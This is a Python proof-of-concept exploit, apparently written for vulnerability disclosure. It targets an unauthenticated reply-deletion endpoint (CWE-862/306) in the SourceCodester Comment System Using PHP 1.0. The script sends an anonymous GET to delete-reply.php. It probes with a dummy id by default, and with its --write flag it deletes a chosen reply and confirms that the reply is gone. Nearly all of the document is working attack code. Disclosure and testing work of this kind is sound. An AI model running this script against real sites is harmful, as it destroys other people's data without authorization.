#!/usr/bin/env python3
"""
V-6 — SourceCodester Comment System Using PHP 1.0
      Unauthenticated delete of any reply (CWE-862 / CWE-306)

Type        : CWE-862 (also CWE-306)
Component   : endpoint/delete-reply.php:4-11
Affected    : 1.0 (nid 16994)
Why it works: plain GET `delete-reply.php?reply=<id>` runs
              DELETE FROM tbl_reply WHERE tbl_reply_id = :id with no session, no CSRF token and
              no ownership check.

Modes
  default  read-only probe (id 999999 -> 0 rows deleted)
  --write  deletes the given reply (lab only)
"""
import argparse
import sys
import urllib.request


def get(url, timeout=20):
    req = urllib.request.Request(url, method="GET")
    req.add_header("User-Agent", "cve-poc/1.0")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", required=True)
    ap.add_argument("--reply-id", type=int, default=1)
    ap.add_argument("--write", action="store_true")
    a = ap.parse_args()
    base = a.base_url.rstrip("/")

    rid = a.reply_id if a.write else 999999
    st, body = get(base + "/endpoint/delete-reply.php?reply=%d" % rid)
    if st in (301, 302):
        print("[+] not vulnerable: redirect (login required?)")
        return 0
    if st != 200:
        print("[?] inconclusive: HTTP %s" % st)
        return 2
    if "Deleted Successfully" in body or "delete" in body.lower():
        print("[*] anonymous DELETE executed (HTTP 200, success alert)")
        if not a.write:
            print("[?] probe id=999999 deleted 0 rows; re-run with --write on a lab to confirm")
            return 2
        st2, page = get(base + "/index.php")
        print("[1] VULNERABLE: reply %d removed anonymously" % rid
              if ('id="reply-%d"' % rid) not in page else "[?] reply still present")
        return 1 if ('id="reply-%d"' % rid) not in page else 2
    print("[?] no success indicator (HTTP 200)")
    return 2


if __name__ == "__main__":
    sys.exit(main())
